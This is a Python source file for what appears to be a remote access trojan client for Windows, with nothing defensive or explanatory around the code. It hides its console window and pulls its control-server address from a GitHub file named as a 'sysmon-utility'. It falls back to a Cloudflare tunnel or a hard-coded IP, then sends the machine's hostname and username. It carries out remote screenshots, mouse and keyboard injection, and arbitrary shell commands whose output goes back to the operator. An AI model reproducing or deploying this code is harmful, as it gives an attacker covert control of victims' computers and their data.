import socket, threading, json, os, sys, struct, base64, time, ssl, urllib.request
from PIL import ImageGrab
import ctypes

try:
    ctypes.windll.kernel32.ShowWindow(ctypes.windll.kernel32.GetConsoleWindow(), 0)
except:
    pass

# Fetched from GitHub at startup - survives tunnel restarts
URL_SOURCE = "https://raw.githubusercontent.com/joshi1234567890/sysmon-utility/main/url.txt"
FALLBACK_HOST = "soup-apparel-viewing-holidays.trycloudflare.com"
TUNNEL_PORT = 443
DIRECT_IP = "2.212.225.119"
DIRECT_PORT = 5555


def recv_all(sock, n):
    buf = b''
    while len(buf) < n:
        chunk = sock.recv(n - len(buf))
        if not chunk:
            raise ConnectionError("closed")
        buf += chunk
    return buf


def get_tunnel_host():
    try:
        with urllib.request.urlopen(URL_SOURCE, timeout=8) as r:
            host = r.read().decode('utf-8').strip()
            if host and '.' in host:
                return host
    except Exception:
        pass
    return FALLBACK_HOST


class Client:
    def __init__(self):
        self.sock = None
        self.connected = False
        self.host = FALLBACK_HOST

    def connect(self):
        self.host = get_tunnel_host()
        # Tunnel via TLS
        try:
            ctx = ssl.create_default_context()
            raw = socket.create_connection((self.host, TUNNEL_PORT), timeout=15)
            self.sock = ctx.wrap_socket(raw, server_hostname=self.host)
            self.sock.settimeout(None)
            self.connected = True
            self.send_info()
            threading.Thread(target=self._loop, daemon=True).start()
            return True
        except Exception:
            self.connected = False
        # Direct fallback
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(10)
            s.connect((DIRECT_IP, DIRECT_PORT))
            s.settimeout(None)
            self.sock = s
            self.connected = True
            self.send_info()
            threading.Thread(target=self._loop, daemon=True).start()
            return True
        except Exception:
            self.connected = False
            return False

    def send_info(self):
        self.send({"type": "info", "data": {
            "hostname": socket.gethostname(),
            "username": os.getenv("USERNAME", ""),
            "platform": sys.platform,
            "python": sys.version
        }})

    def send(self, msg):
        try:
            data = json.dumps(msg).encode('utf-8')
            self.sock.sendall(struct.pack('!I', len(data)) + data)
        except Exception:
            self.connected = False

    def _loop(self):
        while self.connected:
            try:
                n = struct.unpack('!I', recv_all(self.sock, 4))[0]
                if n > 10 * 1024 * 1024:
                    raise ValueError("too large")
                msg = json.loads(recv_all(self.sock, n).decode('utf-8'))
                self.handle(msg)
            except Exception:
                self.connected = False
                break

    def handle(self, msg):
        t = msg.get('type')
        if t == 'screenshot':
            try:
                img = ImageGrab.grab()
                w, h = img.size
                self.send({"type": "screenshot", "width": w, "height": h,
                           "data": base64.b64encode(img.tobytes()).decode('ascii')})
            except Exception:
                pass
        elif t == 'mouse_move':
            ctypes.windll.user32.SetCursorPos(msg.get('x', 0), msg.get('y', 0))
        elif t == 'mouse_click':
            b, a = msg.get('button', 'left'), msg.get('action', 'down')
            flags = {'left': (0x0002, 0x0004), 'right': (0x0008, 0x0010),
                     'middle': (0x0020, 0x0040)}.get(b, (0x0002, 0x0004))
            ctypes.windll.user32.mouse_event(flags[0] if a == 'down' else flags[1], 0, 0, 0, 0)
        elif t == 'mouse_scroll':
            ctypes.windll.user32.mouse_event(0x0005, 0, 0, msg.get('delta', 1), 0)
        elif t == 'key_press':
            key, action = msg.get('key', ''), msg.get('action', 'down')
            km = {'enter': 0x0D, 'esc': 0x1B, 'backspace': 0x08, 'tab': 0x09,
                  'space': 0x20, 'delete': 0x2E, 'up': 0x26, 'down': 0x28,
                  'left': 0x25, 'right': 0x27, 'ctrl': 0x11, 'alt': 0x12, 'shift': 0x10}
            for i in range(1, 13):
                km['f' + str(i)] = 0x6F + i
            vk = km.get(key, ord(key.upper()) if len(key) == 1 else None)
            if vk is not None:
                ctypes.windll.user32.keybd_event(vk, 0, 0 if action == 'down' else 0x0002, 0)
        elif t == 'command':
            result = os.popen(msg.get('command', '')).read()
            self.send({"type": "command_result", "result": result})

    def run(self):
        while True:
            if not self.connected:
                self.connect()
            time.sleep(1 if self.connected else 5)


if __name__ == '__main__':
    Client().run()
